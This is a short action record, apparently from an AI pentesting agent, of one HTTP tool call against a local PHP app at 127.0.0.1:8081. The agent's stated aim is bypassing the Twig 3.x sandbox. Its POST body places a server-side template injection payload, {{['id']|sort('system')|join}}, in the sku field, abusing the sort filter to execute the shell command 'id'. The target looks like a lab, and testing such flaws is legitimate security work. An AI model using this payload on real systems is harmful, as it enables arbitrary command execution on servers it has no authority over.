# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试Twig 3.x attribute函数与sort filter绕过沙箱

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察/sku_system.php是否回显命令执行结果或Twig报错差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku={{['id']|sort('system')|join}}\u0026name=ssti_sort_test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"human_readable_thought":"测试Twig 3.x attribute函数与sort filter绕过沙箱","identifier":"twig_sandbox_bypass_final_test","next_movements":[{"id":"twig_raw_filter_test","op":"done"},{"id":"twig_sandbox_bypass_variants","op":"done"}]}
```

